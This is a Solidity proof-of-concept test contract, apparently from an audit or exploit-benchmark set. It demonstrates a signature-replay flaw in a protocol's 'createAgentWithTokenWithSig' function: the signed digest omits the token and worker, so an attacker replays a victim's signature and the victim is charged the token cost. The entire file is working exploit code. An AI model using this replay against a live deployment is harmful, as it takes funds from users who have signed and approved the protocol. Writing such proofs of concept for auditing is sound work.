// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xA77AC);
        address worker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Protocol setup: enable mockToken as payment token with a real cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (normal setup).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim signs a deployment digest. The digest binds only
        // (projectId, base64Proposal, serverURL) -- NOT tokenAddress or worker.
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the victim's signature, substituting a costly token
        // and their own worker. The victim is charged CREATE_AGENT_OP.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, worker, url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertLt(afterBal, beforeBal, "victim did not lose funds");
    }
}
